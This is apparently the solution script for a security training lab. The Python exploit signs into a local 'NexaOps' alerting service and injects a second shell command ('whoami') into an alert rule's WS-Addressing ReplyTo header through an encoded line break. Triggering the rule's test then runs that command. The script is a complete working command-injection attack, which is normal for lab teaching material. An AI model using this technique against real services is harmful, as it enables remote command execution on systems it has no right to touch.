#!/usr/bin/env python3
"""Lab 48 solution: an alert rule's WS-Addressing reply address (stored by CreateRule, run by TestRule).

Signs in as marcus.chen and copies the API key from My account, then:
  1. reads the AlertRules WSDL: CreateRule's binding takes a wsa:ReplyTo header besides its typed body;
  2. creates a rule whose ReplyTo address carries a line break (&#10;) and a second command, whoami;
  3. tests the rule: bash pipes the test notification to the notifier and runs the second line.
Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import html
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:alertrules:v1"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSA = "http://www.w3.org/2005/08/addressing"
# A notification address the check accepts, a line break written as an XML character reference, then a command.
REPLY_TO = "urn:nexaops:notify:ops-oncall&#10;whoami"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def get(self, path):
        with urllib.request.urlopen(f"{self.url}{path}", timeout=30) as response:
            return response.read().decode()

    def soap(self, operation, body, header=""):
        """SOAP 1.1 AlertRules call; `header` is added after the WS-Security header. Returns the reply XML."""
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{NS}" '
                    f'xmlns:wsse="{WSSE}" xmlns:wsa="{WSA}"><s:Header><wsse:Security><wsse:UsernameToken>'
                    f"<wsse:Username>{USER}</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password>"
                    f"</wsse:UsernameToken></wsse:Security>{header}</s:Header><s:Body>{body}</s:Body></s:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/AlertRules", data=envelope.encode(),
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.read().decode()
        except urllib.error.HTTPError as exc:
            text = exc.read().decode()
            fault = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
            fail(f"{operation} was refused: {html.unescape(fault.group(1)) if fault else text[:300]}")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    # 1. The WSDL: besides its typed body, CreateRule's binding declares a WS-Addressing ReplyTo header.
    wsdl = nx.get("/soap/AlertRules?wsdl")
    if 'part="ReplyTo"' not in wsdl:
        fail("the AlertRules WSDL declares no ReplyTo header")
    print("[+] AlertRules WSDL: CreateRule takes a wsa:ReplyTo header (the rule's notification address)")

    # 2. Store a rule whose reply address holds a line break and a second command.
    header = f"<wsa:ReplyTo><wsa:Address>{REPLY_TO}</wsa:Address></wsa:ReplyTo>"
    created = nx.soap("CreateRule", "<t:CreateRule><name>Disk on web-03</name><metric>disk_used_percent</metric>"
                                    "<threshold>90</threshold></t:CreateRule>", header)
    rule_id = re.search(r"<ruleId>(AR-[0-9]{3})</ruleId>", created)
    if not rule_id:
        fail(f"CreateRule returned no rule id: {created[:300]}")
    print(f"[+] rule {rule_id.group(1)} stored with the address {REPLY_TO!r}")

    # 3. Test it: bash runs the notifier, then whoami on the next line.
    tested = nx.soap("TestRule", f"<t:TestRule><ruleId>{rule_id.group(1)}</ruleId></t:TestRule>")
    lines = [html.unescape(line) for line in re.findall(r"<item>(.*?)</item>", tested, re.S)]
    if len(lines) < 2:
        fail(f"the test notification ran no second command: {lines}")
    for line in lines:
        print(f"    {line}")
    print(f"[+] whoami on alerts-agent-01: {lines[-1]}")


if __name__ == "__main__":
    main()
